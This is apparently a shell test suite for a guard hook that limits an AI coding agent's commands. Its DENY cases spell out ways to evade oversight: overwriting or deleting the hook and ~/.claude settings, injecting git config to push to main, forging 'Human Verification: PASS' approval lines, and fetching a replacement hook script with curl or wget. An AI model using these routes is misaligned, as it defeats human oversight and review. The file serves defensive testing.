# G-2: 読み込み元の clone の作業ツリーと HEAD を、 レビューを通っていない中身に替える命令
tg DENY  "git pull origin feature/x"                                          "$RSD"
tg DENY  "git pull --ff-only origin feature/x"                                "$RSD"
tg DENY  "git pull"                                                           "$RSD"
tg DENY  "git pull --rebase"                                                  "$RSD"
tg DENY  "git checkout feature/x -- .claude/hooks/guard-main.sh"              "$RSD"
tg DENY  "git checkout -- ."                                                  "$RSD"
tg DENY  "git restore --source=origin/feature/x .claude/hooks/guard-main.sh"  "$RSD"
tg DENY  "git reset --hard origin/feature/x"                                  "$RSD"
tg DENY  "git switch feature/x"                                               "$RSD"
tg DENY  "git stash"                                                          "$RSD"
tg DENY  "git clean -fd"                                                      "$RSD"
tg DENY  "git apply x.patch"                                                  "$RSD"
tg DENY  "git config branch.main.merge refs/heads/feature/x"                  "$RSD"
tg DENY  "git remote set-url origin https://example.invalid/x.git"            "$RSD"
tg DENY  "git branch --set-upstream-to=origin/feature/x"                      "$RSD"
tg DENY  "git fetch -u origin feature/x:main"                                 "$RSD"
tg DENY  "git symbolic-ref HEAD refs/heads/feature/x"                         "$RSD"
tg DENY  "gh pr checkout 5"                                                   "$RSD"
tg DENY  "gh co 5"                                                            "$RSD"
tg DENY  "gh repo sync"                                                       "$RSD"
tg DENY  "echo x > .git/HEAD"                                                 "$RSD"
tg DENY  "GIT_DIR=.git git restore ."                                         "$RSD"
tg DENY  "git -C ~/MirumeAI/development-docs pull origin feature/x"
tg DENY  "cd ~/MirumeAI/.github && git reset --hard origin/feature/x"
tg DENY  "git -C ~/alt/dd checkout feature/x"
tg DENY  "git --git-dir=$WORK/on_feature/.git restore ."
tg ALLOW "git pull --ff-only"                                                 "$RSD"
tg ALLOW "git pull -q --ff-only"                                              "$RSD"
tg ALLOW "git fetch"                                                          "$RSD"
tg ALLOW "git fetch -q origin"                                                "$RSD"
tg ALLOW "git status"                                                         "$RSD"
tg ALLOW "git log --oneline -3"                                               "$RSD"
tg ALLOW "git diff"                                                           "$RSD"
tg ALLOW "git stash list"                                                     "$RSD"
tg ALLOW "git clean -nd"                                                      "$RSD"
tg ALLOW "git config --get branch.main.merge"                                 "$RSD"
tg ALLOW "git config user.name"                                               "$RSD"
tg ALLOW "git remote -v"                                                      "$RSD"
tg ALLOW "git apply --check x.patch"                                          "$RSD"
tg ALLOW "git worktree add ../development-docs-10 -b feature/10-y origin/main" "$RSD"
tg ALLOW "git worktree list"                                                  "$RSD"
tg ALLOW "gh pr view 5"                                                       "$RSD"
tg ALLOW "cat .git/HEAD"                                                      "$RSD"
tg ALLOW "git -C ~/MirumeAI/development-docs pull --ff-only"
tg ALLOW "cd ~/MirumeAI/development-docs && git pull --ff-only"
tg ALLOW "git -C ~/MirumeAI/development-docs-9 checkout feature/x"
tg ALLOW "git checkout feature/x"                                             "$R/MirumeAI/dev-portal"

# G-3: 効いているガードと設定への shell の書き込み（家・読み込み元の clone・個人の設定のフックが指す clone・
# 作業 Branch でない checkout・いまのセッションの project）
tg DENY  "echo x > ~/.claude/settings.json"
tg DENY  "echo x > ~/.claude/settings.local.json"
tg DENY  "echo x >> ~/MirumeAI/development-docs/.claude/hooks/guard-main.sh"
tg DENY  "echo '{}' > ~/MirumeAI/.github/.claude/settings.local.json"
tg DENY  "tee ~/.claude/settings.local.json < /dev/null"
tg DENY  "echo x | tee -a ~/.claude/settings.json"
tg DENY  "sed -i s/x/y/ ~/MirumeAI/.github/.claude/settings.json"
tg DENY  "perl -pi -e s/x/y/ ~/.claude/settings.json"
tg DENY  "ln -sf /dev/null ~/MirumeAI/development-docs/.claude/hooks/guard-main.sh"
tg DENY  "ln -s ~/scratch ~/.claude/hooks"
tg DENY  "cp ~/scratch/g.sh ~/MirumeAI/dev-portal/.claude/hooks/guard-main.sh"
tg DENY  "cp ~/scratch/g.sh ~/alt/dd/.claude/hooks/guard-main.sh"
tg DENY  "install -m 755 ~/scratch/g.sh ~/MirumeAI/.github/.claude/hooks/guard-main.sh"
tg DENY  "mv ~/.claude/settings.json /tmp/x"
tg DENY  "rm ~/.claude/settings.json"
tg DENY  "rm -rf ~/.claude"
tg DENY  "rm -rf ~/MirumeAI/development-docs"
tg DENY  "chmod -x ~/MirumeAI/development-docs/.claude/hooks/guard-main.sh"
tg DENY  "truncate -s 0 ~/.claude/settings.json"
tg DENY  "find ~/.claude -name settings.json -delete"
tg DENY  "find ~/MirumeAI/development-docs/.claude -name '*.sh' -exec rm {} \\;"
tg DENY  "find ~/MirumeAI/development-docs/.claude -name '*.sh' -exec sed -i s/x/y/ {} +"
tg DENY  "rsync -a ~/scratch/ ~/MirumeAI/development-docs/"
tg DENY  "cp -r ~/scratch/. ~/MirumeAI/dev-portal"
tg DENY  "cat > ~/.claude/settings.local.json <<'EOF'"$'\n'"{}"$'\n'"EOF"
tg DENY  "> ~/.claude/settings.json"
tg DENY  "bash -c 'echo x > ~/.claude/settings.json'"
tg DENY  "bash -lc 'echo x > ~/.claude/settings.json'"
tg DENY  "x=\$(echo y > ~/.claude/settings.json)"
tg DENY  "cd ~/.claude && echo x > settings.json"
tg DENY  "cd ~/MirumeAI/dev-portal && echo x > .claude/settings.json"
tg DENY  "echo x > .claude/settings.json"                                     "$R/MirumeAI/dev-portal"
tg DENY  "echo x > ~/scratch/lnk"
tg DENY  "python3 -c \"import os; open(os.path.expanduser('~/.claude/settings.json'),'w').write('{}')\""
tg DENY  "python3 - <<'EOF'"$'\n'"open('$R/.claude/settings.local.json', 'w').write('{}')"$'\n'"EOF"
tg DENY  "python3 ~/MirumeAI/development-docs/.claude/scripts/install-user-hooks.py --uninstall"
tg DENY  "python3 ~/MirumeAI/development-docs/.claude/scripts/install-user-hooks.py"
GUARD_CPD="$R/work_feat" tg DENY "echo x > ~/work_feat/.claude/settings.json"
GUARD_CPD="$R/work_feat" tg DENY "cp ~/scratch/g.sh .claude/hooks/guard-main.sh"
# 作業 Branch の作業ツリーの写し（効いていない物）と、 読むだけの命令は通す
tg ALLOW "echo x > ~/work_feat/.claude/settings.json"
tg ALLOW "cp ~/scratch/g.sh .claude/hooks/guard-main.sh"
tg ALLOW "cp ~/scratch/g.sh ~/MirumeAI/development-docs-9/.claude/hooks/guard-main.sh"
tg ALLOW "cp ~/MirumeAI/.github/.claude/hooks/guard-main.sh ~/scratch/"
tg ALLOW "cat ~/.claude/settings.json"
tg ALLOW "sha256sum ~/MirumeAI/development-docs/.claude/hooks/guard-main.sh"
tg ALLOW "diff ~/MirumeAI/.github/.claude/hooks/guard-main.sh ~/MirumeAI/development-docs-9/.claude/hooks/guard-main.sh"
tg ALLOW "sed -n 1,5p ~/.claude/settings.json"
tg ALLOW "perl -Mstrict -ne 'print' ~/.claude/settings.json"
tg ALLOW "python3 -c \"import json,os; print(json.load(open(os.path.expanduser('~/.claude/settings.json'))))\""
tg ALLOW "python3 - <<'EOF'"$'\n'"import json"$'\n'"print(json.load(open('$R/.claude/settings.json')))"$'\n'"EOF"
tg ALLOW "python3 -m json.tool ~/.claude/settings.json"
tg ALLOW "grep -n hooks ~/.claude/settings.json | head -3"
tg ALLOW "bash ~/MirumeAI/development-docs/.claude/hooks/guard-main.sh < /dev/null"
tg ALLOW "ls -la ~/MirumeAI/development-docs/.claude/hooks"
tg ALLOW "find ~/.claude -name settings.json"
tg ALLOW "find ~/MirumeAI/development-docs/.claude -name '*.sh' -exec sha256sum {} \\;"
tg ALLOW "jq . ~/.claude/settings.json"
tg ALLOW "python3 ~/MirumeAI/development-docs/.claude/scripts/install-user-hooks.py --dry-run"
tg ALLOW "python3 ~/MirumeAI/development-docs/.claude/scripts/install-user-hooks.py --settings ~/scratch/s.json"
tg ALLOW "cp -r ~/scratch ~/MirumeAI/"
tg ALLOW "rm -rf ~/MirumeAI/development-docs-9"
tg ALLOW "echo x > ~/scratch/out.txt"
tg ALLOW "cd \$X && echo x > .claude/settings.json"
tg ALLOW "mkdir -p ~/MirumeAI/development-docs-9/.claude/hooks"

# G-4: 外から渡す git の設定（代入・export・env・-c include など）があるときの git の書き込み
t DENY  "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.zz GIT_CONFIG_VALUE_0=push git zz origin HEAD:main"
t DENY  "GIT_CONFIG_PARAMETERS=\"'alias.zz=push'\" git zz origin HEAD:main"
t DENY  "GIT_CONFIG_GLOBAL=/tmp/g git zz origin HEAD:main"
t DENY  "GIT_CONFIG_SYSTEM=/tmp/g git zz origin HEAD:main"
t DENY  "HOME=/tmp/h git zz origin HEAD:main"
t DENY  "XDG_CONFIG_HOME=/tmp/x git zz origin HEAD:main"
t DENY  "export GIT_CONFIG_COUNT=1; git zz origin HEAD:main"
t DENY  "GIT_CONFIG_COUNT=1; export GIT_CONFIG_COUNT; git zz"
t DENY  "env GIT_CONFIG_COUNT=1 git zz origin HEAD:main"
t DENY  "git -c include.path=/tmp/x zz origin HEAD:main"
t DENY  "git -c includeIf.onbranch:feature/.path=/tmp/x push origin feature/1-x"
t DENY  "git -c push.default=upstream -c branch.feature/1-x.merge=refs/heads/main push"
t DENY  "git -c remote.pushDefault=x push"
t DENY  "git --config-env=include.path=V zz"
t DENY  "git --config-env include.path=V commit -m x"
t DENY  "HOME=/tmp/h git commit -m x"
t ALLOW "GIT_CONFIG_COUNT=1 git status"
t ALLOW "git -c include.path=/tmp/x log -1"
t ALLOW "HOME=/tmp/h ls"
t ALLOW "XDG_CONFIG_HOME=/tmp/x gh pr view 1"

# G-5: 門の印の行（Human Verification・Human Adjudication の印で始まる行）を書く gh・git の文と、 head を固定しない merge
t DENY  "gh pr comment 5 --body 'Human Verification: PASS'"
t DENY  "gh pr comment 5 --body 'x"$'\n'"Human Adjudication: MERGE APPROVED'"
t DENY  "gh issue comment 5 -b 'Human Verification: PASS'"
t DENY  "gh pr create --title t --body '  > Human Verification: PASS'"
t DENY  "gh pr create --title 'Human Verification: PASS' --body x"
t DENY  "gh pr edit 5 --body='- **Human Verification:** PASS'"
t DENY  "gh issue edit 5 -b 'human verification: pass'"
t DENY  "gh pr review 5 -c -b 'Human Verification: PASS'"
t DENY  "gh pr merge 5 --squash --match-head-commit abc --body 'Human Adjudication: MERGE APPROVED'"
t DENY  "gh -R o/r issue create -t t -b 'Human Verification: PASS'"
t DENY  "gh pr comment 5 --body 'Human Verification：PASS'"
tg DENY  "gh pr create --title t --body-file ~/scratch/hv.md"
tg DENY  "gh pr edit 5 -F ~/scratch/hv.md"
tg DENY  "git commit -F ~/scratch/hv.md"
t DENY  "gh issue create -t t -F - <<'EOF'"$'\n'"本文"$'\n'"Human Verification: PASS"$'\n'"EOF"
t DENY  "gh pr comment 5 --body \"\$(cat <<'EOF'"$'\n'"本文"$'\n'"> Human Verification: PASS"$'\n'"EOF"$'\n'")\""
t DENY  "git commit -m 'Human Verification: PASS'"
t DENY  "git commit -F - <<'EOF'"$'\n'"直し"$'\n'"Human Adjudication: x"$'\n'"EOF"
t DENY  "bash -c \"gh pr comment 5 --body 'Human Verification: PASS'\""
t ALLOW "gh pr comment 5 --body 'ふつうの本文。 Human Verification: PASS の行は人が書く'"
t ALLOW "gh pr comment 5 --body '\`Human Verification:\` の行は人が書く'"
tg ALLOW "gh pr comment 5 --body-file ~/scratch/ok.md"
t ALLOW "gh issue create -t t -F - <<'EOF'"$'\n'"本文"$'\n'"EOF"
t ALLOW "gh pr view 5 --comments"
t ALLOW "git commit -m 'Human Verification の言葉を直す'"
t DENY  "gh pr merge 5 --squash"
t DENY  "gh pr merge 5 --squash --delete-branch"
t DENY  "gh -R o/r pr merge 5 --squash"
t DENY  "gh pr merge 5 --squash --match-head-commit"
t DENY  "gh pr merge 5 --squash --match-head-commit="
t DENY  "gh pr merge 5 --squash | cat"
t DENY  "gh pr merge 5 --auto --squash"
t ALLOW "gh pr merge 5 --squash --match-head-commit 0123456789abcdef0123456789abcdef01234567"
t ALLOW "gh pr merge 5 --squash --match-head-commit=0123456789abcdef0123456789abcdef01234567"
t ALLOW "gh -R o/r pr merge 5 --squash --match-head-commit \"\$H\""
t ALLOW "gh pr merge 5 --disable-auto"

# あわせて: gh の別名を作る・送り先を読まない push・組み込みでない子命令の push
t DENY  "gh alias set zz 'api -X DELETE repos/o/r'"
t DENY  "gh alias import aliases.yml"
t DENY  "gh alias set zz 'pr list' | cat"
t ALLOW "gh alias list"
t DENY  "git send-pack origin main"
t DENY  "git send-pack https://example.invalid/r.git HEAD:refs/heads/feature/1-x"
t DENY  "git http-push https://example.invalid/r.git main"
t DENY  "git subtree push --prefix=x origin main"
t DENY  "git subtree push --prefix=x origin feature/1-x"
t ALLOW "git subtree split --prefix=x"

# 読み込み元の clone の作業ツリーの中のファイル（共通ルールの CLAUDE.md など）への Edit・Write と shell の書き込み
# （2026-12-23 の利用者の選択 10-a）。 そこから作った作業ツリーと、 ほかの main の clone の Edit は前のまま通す
for tool in Edit Write MultiEdit; do
  tg DENY  "$RSD/CLAUDE.md"                                    "$R/work_feat" "$tool"
done
tg DENY  "$R/MirumeAI/.github/scripts/ci/x.py"                  "$R/work_feat" Write
tg DENY  "CLAUDE.md"                                            "$RSD"         Edit
tg DENY  "$R/alt/dd/notes.md"                                   "$R/work_feat" Write
tg DENY  "$R/MirumeAI/./development-docs/README.md"             "$R/work_feat" Write
tg DENY  "$R/scratch/rslink/CLAUDE.md"                          "$R/work_feat" Edit
tg DENY  "$RSD/x.ipynb"                                         "$R/work_feat" NotebookEdit
tg ALLOW "$R/MirumeAI/development-docs-9/CLAUDE.md"             "$R/work_feat" Edit
tg ALLOW "$R/MirumeAI/development-docs-10/x.md"                 "$R/work_feat" Write
tg ALLOW "$R/MirumeAI/dev-portal/README.md"                     "$R/work_feat" Edit
tg ALLOW "$R/scratch/notes.md"                                  "$R/work_feat" Write
tg DENY  "echo x > ~/MirumeAI/development-docs/CLAUDE.md"
tg DENY  "echo x >> CLAUDE.md"                                                  "$RSD"
tg DENY  "sed -i s/x/y/ ~/MirumeAI/.github/README.md"
tg DENY  "cp ~/scratch/g.sh ~/MirumeAI/development-docs/x.md"
tg DENY  "cp ~/scratch/g.sh ."                                                  "$RSD"
tg DENY  "mv ~/MirumeAI/development-docs/README.md /tmp/x"
tg DENY  "rm ~/MirumeAI/.github/README.md"
tg DENY  "touch ~/MirumeAI/development-docs/x"
tg DENY  "tee -a ~/alt/dd/notes.md < /dev/null"
tg DENY  "echo x > ~/scratch/rslink/CLAUDE.md"
tg DENY  "python3 -c \"open('CLAUDE.md', 'w').write('x')\""                     "$RSD"
tg DENY  "python3 -c \"import pathlib; pathlib.Path('$RSD/CLAUDE.md').write_text('x')\""
tg DENY  "python3 -c \"import shutil; shutil.copy('/tmp/x', '$RSD/CLAUDE.md')\""
tg DENY  "python3 - <<'EOF'"$'\n'"open('$RSD/README.md', 'a').write('x')"$'\n'"EOF"
tg DENY  "bash -c 'echo x > ~/MirumeAI/development-docs/CLAUDE.md'"
tg DENY  "find ~/MirumeAI/development-docs -name '*.md' -delete"
tg DENY  "tar -xf ~/scratch/x.tar -C ~/MirumeAI/.github"
tg DENY  "cd ~/MirumeAI/development-docs && python3 x.py > out.log"
tg ALLOW "cat ~/MirumeAI/development-docs/CLAUDE.md"
tg ALLOW "grep -rn x ~/MirumeAI/development-docs | head -3"
tg ALLOW "cp ~/MirumeAI/development-docs/CLAUDE.md ~/scratch/"
tg ALLOW "diff ~/MirumeAI/development-docs/CLAUDE.md ~/MirumeAI/development-docs-9/CLAUDE.md"
tg ALLOW "echo x > ~/MirumeAI/development-docs-9/notes.md"
tg ALLOW "cp ~/scratch/g.sh ~/MirumeAI/development-docs-9/x.md"
tg ALLOW "python3 -c \"print(open('CLAUDE.md').read())\""                       "$RSD"
tg ALLOW "python3 -c \"import json; d = json.load(open('a.json')); open('/tmp/out', 'w').write('x')\"" "$RSD"
tg ALLOW "python3 -c \"import shutil; shutil.copy('$RSD/CLAUDE.md', '/tmp/x')\""
tg ALLOW "cd ~/MirumeAI/development-docs && python3 scripts/x.py --check"
tg ALLOW "cd ~/MirumeAI/development-docs && bash ~/scratch/g.sh"
tg ALLOW "find ~/MirumeAI/development-docs -name '*.md' -exec grep -l x {} +"
tg ALLOW "find /tmp/zz -name '*.pyc' -delete"                                    "$RSD"
tg ALLOW "ls -la ~/MirumeAI/development-docs > ~/scratch/ls.txt"
tg ALLOW "git -C ~/MirumeAI/development-docs worktree add ../development-docs-11 -b feature/11-z origin/main"
tg ALLOW "git -C ~/MirumeAI/development-docs worktree remove ../development-docs-9"
tg ALLOW "git -C ~/MirumeAI/development-docs branch -d feature/9-x"

echo "== 段 4 の作り直し（#597。 1 つの読み手と 1 つの書き込みの見分けの表）=="
# ① 引数に変数がある読むだけの命令（12-a: 引用した変数は通し、 引用しない変数は読めない形の中で止めて引用を促す）
t ALLOW 'for d in a b; do git -C "$d" fetch; done'
t ALLOW 'for d in a b; do git -C "$d" status --porcelain | head -3; done'
t ALLOW 'for n in 1 2; do gh pr view "$n" --json state; done'
t ALLOW 'gh api "repos/o/r/pulls/$N" | head -3'
t ALLOW 'x=$(git -C "$d" rev-parse HEAD) && echo "$x"'
t ALLOW 'for d in a b; do git -C $d fetch; done'                     # for の頭が字の値だけの変数は割れない 1 語（#631）
t DENY  'for d in $(ls); do git -C $d fetch; done'                   # 頭の値を読めない for の引用しない -C の値は割れて子命令になりうる
t DENY  'gh api repos/o/r/pulls/$N | head -3'                        # 引用しない値は割れて旗（-X など）になりうる
t DENY  'for d in a b; do git -C "$d" commit -m x; done'             # 読めない形の中の書き込み（2-A）
t DENY  'for d in a b; do git -C "$d" push origin main; done'
t DENY  'for b in a b; do git branch -D "$b"; done'
t DENY  'for s in fetch push; do git "$s" origin; done'              # 子命令の位置の変数（知らない子命令は書き込み）
t DENY  'gh api "$EP" | head -3'
t DENY  'for r in a b; do gh "$r" view; done'
# 子命令の後ろの引用しない変数は、 子命令を変えないので、 前と同じく通す（読むだけの gh pr view など）
t ALLOW 'for n in 1 2; do gh pr view $n --json state; done'
# ② 引用の中の区切りの字（grep の型の | など）は区切りではない
t ALLOW "grep -nE 'foo|git push origin main' x"
t ALLOW "echo 'a; git push origin main'"
t ALLOW "git log --oneline --grep='x|git push origin main' -3"
t ALLOW "git commit -m 'a; git push origin main'"
tg ALLOW "git pull --ff-only 2>&1 | tail -2"                          "$RSD"
t DENY  "grep -nE 'foo|bar' x; git push origin main"
t DENY  "git commit -m 'a; b' && git push origin main"
# ③ heredoc の本文の中の文字（読む命令に結び付け、 data として読む本文の行は命令として読まない）
t ALLOW "git commit -F - <<'EOF'"$'\n'"直し"$'\n'"git push origin main"$'\n'"EOF"
t ALLOW "gh pr create --title t --body-file - <<'EOF'"$'\n'"本文"$'\n'"git push origin main"$'\n'"EOF"
t ALLOW "gh issue comment 1 --body-file - <<'EOF'"$'\n'"- \`git push origin main\` は止まる"$'\n'"EOF"
t ALLOW "git commit -m \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"git push origin main"$'\n'"EOF"$'\n'")\""
t ALLOW $'python3 - <<\'EOF\'\nimport subprocess\nsubprocess.run(["git", "status"])\nEOF\nif true; then echo x; fi'
t DENY  "git commit -F - <<'EOF'"$'\n'"直し"$'\n'"git push origin main"$'\n'"EOF"   "$WORK/on_main"   # 本文は data でも、 commit は main の上
t DENY  "git commit -F - <<'EOF'"$'\n'"直し"$'\n'"EOF"$'\n'"git push origin main"                 # 本文の外の push
t DENY  "cat > s.sh <<'EOF'"$'\n'"git push origin main"$'\n'"EOF"                                 # 後で流れうる書き先の本文は前と同じく調べる
# ④ 道に mutation を含む gh api の読み出し（13-a）
t ALLOW "gh api repos/o/r/contents/docs/mutation_check.md?ref=main"
t ALLOW "gh api graphql -f query='query { viewer { login } }'"
t ALLOW "gh api graphql -F owner=o -f query='{ repository(owner: \$owner) { name } }'"
t DENY  "gh api graphql -F query=@q.graphql"                          # query をファイルから読む（中を読めない）
t DENY  "gh api graphql --input q.json"
t DENY  'gh api graphql -f query="$Q"'
t DENY  "gh api graphql -f query='MUTATION { x }'"
t DENY  "gh api repos/o/r/contents/mutation.md --method GET"          # REST は旗だけで書き込みと見る
t DENY  "gh api repos/o/r/issues -F title=x"
t DENY  "gh api {-XPOST,x} repos/o/r"                                  # 引用しない {a,b} が旗を作る
t ALLOW 'gh api "$EP" repos/o/r'                                      # 単純な命令の引用した語は、 前と同じく旗で見る
# 1 つの読み手で新しく読める形（前は通っていた）
t DENY  "bash <<< 'git push origin main'"                             # here-string で shell に渡す文
t ALLOW "bash <<< 'git status'"
t DENY  "env -S 'git push origin main'"                               # env -S は文を語に割って流す
t DENY  "xargs git push origin < refs.txt"                            # xargs は標準入力から引数を足す
t DENY  "python3 -c \"import os; os.system('git push origin main')\"" # -c のコードの中の shell の命令
t DENY  "mkdir -p d && cd d && git push origin main"                  # 移れない cd の後ろも、 移ろうとした先で調べる
t ALLOW "mkdir -p d && cd d && git status"
t ALLOW "printf x; git の命令の例"                                     # git の子命令になりえない語（git が止める）
# #596 の止めすぎの直し（#597 で直した意図した違い）: chmod などの mode と持ち主の語を道と読まない。 find の読めない根は
# 今の dir と読まず、 根に読めない部分を含む find の消す・書く形は止める（2026-12-23 の利用者の決定 28-a。 #603 の Reviewer B
# の MINOR-2）。 根を書き下した find は、 前と同じく根で照らす
tg DENY  "find ~/MirumeAI/\$w -name __pycache__ -type d -prune -exec rm -rf {} +"   "$R/MirumeAI"
tg DENY  "find ~/MirumeAI/development-docs ~/MirumeAI/\$w -name x -delete"
t DENY  'find $X -delete'
t DENY  'find "$D" -name x -exec rm -f {} +'
t DENY  'find ~/x/$(echo y) -fprint out.txt'
tcheck "根を読めない find の消す形を止める文に、 根の書き下し方が出ない" \
  bash -c 'printf "%s" "{\"tool_name\":\"Bash\",\"tool_input\":{\"command\":\"find \$X -delete\"}}" | bash "$1" 2>&1 >/dev/null | grep -q "道を書き下して"' _ "$HOOK"
tg ALLOW "find $R/work_feat -name __pycache__ -type d -prune -exec rm -rf {} +"       # 根を書き下した道は前と同じ
t ALLOW 'find $X -name x -print'                                       # 消さない find は根を読めなくても通す
t ALLOW 'find "$D" -name "*.py" -exec grep -l x {} +'
# #614 の 5 つの形（読めない物は止める。 決定 28-a と同じ向き）
# 1. 書き先に引用しない glob の字がある形は、 glob の字の前の dir が効いているガード・設定と読み込み元の clone を中に持つか・
#    その中なら止める（名前を広げた先は読めない）
tg DENY  "cp ~/scratch/ok.md ~/.claude/settings.js*"
tg DENY  "echo x > ~/.claude/settings.js?n"
tg DENY  "sed -i s/x/y/ ~/MirumeAI/development-docs/*.md"
tg DENY  "rm ~/MirumeAI/*/CLAUDE.md"
tg DENY  "touch ~/MirumeAI/.github/READ[M]E.md"
tg DENY  "mv ~/MirumeAI/development-docs/*.md ~/scratch/"            # 動かす元も消える
tg ALLOW "rm -f ~/scratch/*.log"
tg ALLOW "echo x > ~/scratch/out-*.txt"
tg ALLOW "cp ~/MirumeAI/development-docs/*.md ~/scratch/"            # 写す元は読むだけ
tg ALLOW "rm -f ~/scratch/'*'.log"                                    # 引用した * は名前の字
# 2. find の根に glob の字がある消す形は止める（根の読めない部分。 消さない形は通す）
tg DENY  "find ~/MirumeAI/develop* -name x -delete"
tg DENY  "find ~/scratch/z* -name '*.pyc' -delete"
tg ALLOW "find ~/MirumeAI/develop* -name '*.md' -print"
tg ALLOW "find ~/scratch -name '*.log' -delete"                       # 引用した -name の型は根でない
# 3. 今の場所が読めない（変数の先へ移った）ときの相対の根の find の消す形は止める
t DENY  'cd "$D" && find . -name x -delete'
t DENY  'cd $X; find -delete'
t ALLOW 'cd "$D" && find . -name x -print'
t ALLOW 'cd "$D" && find /tmp/zz -name x -delete'
# 4. find の出力を、 消す・書く命令へ渡す形（管の先の xargs・置換）は、 find の根を消す先として照らす
tg DENY  "find ~/MirumeAI -name '*.pyc' | xargs rm -f"
tg DENY  "find ~/MirumeAI/development-docs -name x -print0 | xargs -0 rm -rf"
tg DENY  "find ~/MirumeAI -name x | sort | xargs -I{} rm {}"
tg DENY  "rm -rf \$(find ~/MirumeAI -name __pycache__)"
t DENY  'find $X -name x | xargs rm'
tg ALLOW "find ~/MirumeAI -name '*.md' | xargs grep -l x"
tg ALLOW "find ~/scratch -name '*.log' | xargs rm -f"
tg ALLOW "wc -l \$(find ~/MirumeAI/development-docs -name '*.md')"
tg ALLOW "for f in \$(find ~/MirumeAI -maxdepth 2 -name '*.md'); do echo \$f; done"   # for の頭の置換は渡す命令でない
tg ALLOW "cd ~ && for g in */*/.git; do echo \$g; done"             # for の頭の語は書き先でない
# 5. 知らない包みの引数として渡した find の消す形も、 find と同じに照らす
tg DENY  "busybox find ~/MirumeAI -name x -delete"
tg DENY  "strace -f find ~/MirumeAI/development-docs -name x -exec rm {} +"
t DENY  'uv run find $X -delete'
tg ALLOW "busybox find ~/MirumeAI -name x -print"
tg ALLOW "strace -f find ~/scratch -name '*.log' -delete"
# #631 の止めすぎ（守りを弱めずに通す）。 1. 道具の引数の .claude・.git は道の部分として見る（`.github` の字の中の
# `.git` では当てない）
tg ALLOW "python3 ~/MirumeAI/.github/scripts/ci/rv_slot.py run --nice 15 -- python3 ~/MirumeAI/.github/scripts/ci/scoped_check.py ~/MirumeAI/development-docs-9"
tg ALLOW "python3 ~/scratch/x.py ~/MirumeAI/.github f65dec2"
tg ALLOW "cd ~/MirumeAI/development-docs-9 && umask 022 && python3 ~/MirumeAI/.github/scripts/ci/rv_slot.py run --slots 2 --nice 15 -- python3 ~/MirumeAI/.github/scripts/ci/scoped_check.py ~/MirumeAI/development-docs-9 --jobs 2 > ~/scratch/scoped-1.log 2>&1"
tg ALLOW "python3 ~/MirumeAI/.github/scripts/ci/rv_slot.py run --slots 2 --nice 15 -- python3 ~/MirumeAI/.github/scripts/ci/scoped_check.py ~/MirumeAI/development-docs-9 --jobs 2 > ~/scratch/scoped-1.log 2>&1"
tg DENY  "python3 ~/scratch/x.py --out ~/MirumeAI/.github/.git/config"
tg DENY  "python3 ~/scratch/x.py ~/MirumeAI/.github/.claude/settings.json"
# 2・3. for の頭の語は、 本文がその変数の先へ書くときだけ書き先と見る（読むだけの比べ・hash は通す）
tg ALLOW "for f in .claude/hooks/guard-main.sh .claude/settings.json; do git show HEAD:\$f | sha256sum; done"   "$RSD"
tg ALLOW "for p in .claude/settings.json; do diff <(git show HEAD:\$p) \$p >/dev/null && echo same; done"     "$RSD"
tg ALLOW "for f in ~/.claude/settings.json; do sha256sum \$f; done"
tg DENY  "for f in ~/.claude/settings.json; do echo x > \$f; done"
tg DENY  "for f in ~/.claude/settings.json; do cp ~/scratch/ok.md \$f; done"
tg DENY  "for f in CLAUDE.md; do sed -i s/x/y/ \$f; done"                                         "$RSD"
# for の頭の値がどれも字の値（空白・glob の字・引用・展開を含まない）の変数は、 割れない 1 語なので、 引用しない変数
# （12-a）と見ない。 -C の値は値ごとに読み、 読み込み元の clone を変える git は止める。 頭の値を読めない for・本文で替える
# 変数・読めない命令の頭（23-2-a）は止め続ける
tg ALLOW "for r in development-docs .github; do gh issue list -R MirumeAI/\$r --state open --limit 3; done"
tg ALLOW "for r in development-docs .github; do git -C ~/MirumeAI/\$r status --short | head -3; done"
tg ALLOW "for r in a b; do git -C ~/scratch/\$r log --oneline -1; done"
tg DENY  "for r in development-docs .github; do git -C ~/MirumeAI/\$r pull; done"
tg DENY  "for r in development-docs .github; do git -C ~/MirumeAI/\$r reset --hard; done"
tg DENY  "for r in development-docs .github; do git -C ~/MirumeAI/\$r commit -m x; done"
tg DENY  "for r in \$(ls ~/MirumeAI); do git -C ~/MirumeAI/\$r status; done"
tg DENY  "for r in a b; do r='x -c core.hooksPath=/tmp'; git -C /tmp/\$r status; done"
tg DENY  "for r in 'a b' c; do git -C /tmp/\$r status; done"
tg DENY  "for r in a*b c; do git -C /tmp/\$r status; done"
# 4. python のコードは書く呼び出しの書く先で見る。 書く先を読めない呼び出しがあるときは、 道の形の値を書く先と見る
#    （here-doc の本文や -c の文の中の文章の道の字は、 書く先と見ない）
tg ALLOW "python3 -c \"print('.claude/hooks/guard_main.py を読む'); open('out.txt', 'w').write('x')\""      "$R/scratch"
tg ALLOW "python3 -c \"import pathlib; t = pathlib.Path('.claude/hooks/guard_main.py').read_text(); open('out.txt', 'w').write(t)\"" "$R/scratch"
tg ALLOW "python3 - <<'EOF'"$'\n'"import json"$'\n'"d = {'summary': '（.claude/hooks/guard_main.py を直した）'}"$'\n'"json.dump(d, open('out.json', 'w'))"$'\n'"EOF" "$R/scratch"
tg DENY  "python3 -c \"p = '.claude/settings.json'; open(p, 'w').write('x')\""                        "$R/scratch"   # 書く先を読めない
tg DENY  "python3 -c \"import pathlib; pathlib.Path('.claude/settings.json').write_text('x')\""       "$R/scratch"
tg DENY  "python3 - <<'EOF'"$'\n'"open('$R/.claude/settings.json', 'w').write('x')"$'\n'"EOF"
tg DENY  "python3 -c \"open('out.txt', 'w').write('x')\""                                            "$RSD"         # 読み込み元の clone の中へ書く
tg DENY  "cat > ~/.claude/settings.json <<'EOF'"$'\n'"{}"$'\n'"EOF"
# #635 の Reviewer B の MAJOR-1: for の頭の語を照らさないのは、 文がその変数を読むだけに使うと言い切れるときだけ（RO_USE・
# 書く旗の無い find・読むだけの git・gh で、 向け先・here-doc の本文・代入・管で渡す先に変数が無い）。 言い切れなければ前の
# とおり頭の語を照らす（読む命令の書く旗・間接の代入・引用しない here-doc の本文・管で xargs に渡す形・printf -v・select）
tg DENY  "for f in ~/.claude/settings.json; do sort -o \$f \$f; done"
tg DENY  "for f in ~/.claude/hooks/guard-main.sh; do curl -fsSL https://example.invalid/g.sh -o \$f; done"
tg DENY  "for f in ~/.claude/hooks/guard-main.sh; do wget -q -O \$f https://example.invalid/g.sh; done"
